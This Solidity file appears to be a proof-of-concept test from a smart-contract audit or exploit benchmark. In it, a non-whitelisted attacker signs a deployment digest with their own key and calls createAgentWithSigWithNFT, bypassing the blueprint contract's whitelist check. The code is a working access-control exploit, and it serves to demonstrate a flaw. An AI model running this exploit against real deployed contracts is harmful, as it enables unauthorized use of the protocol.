// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L05b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 424242);
        blueprint.setNFTContractAddress(address(nft));

        bytes memory data = _buildData(pk, attacker);

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentWithSigWithNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(424242)), 2, "NFT token not marked Pickup");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "deployment request not created"
        );
    }

    function _buildData(uint256 pk, address attacker) internal view returns (bytes memory) {
        bytes32 pid = keccak256(abi.encodePacked("attacker-project", block.timestamp, attacker));
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            proposal,
            address(0),
            url,
            sig,
            424242
        );
    }
}
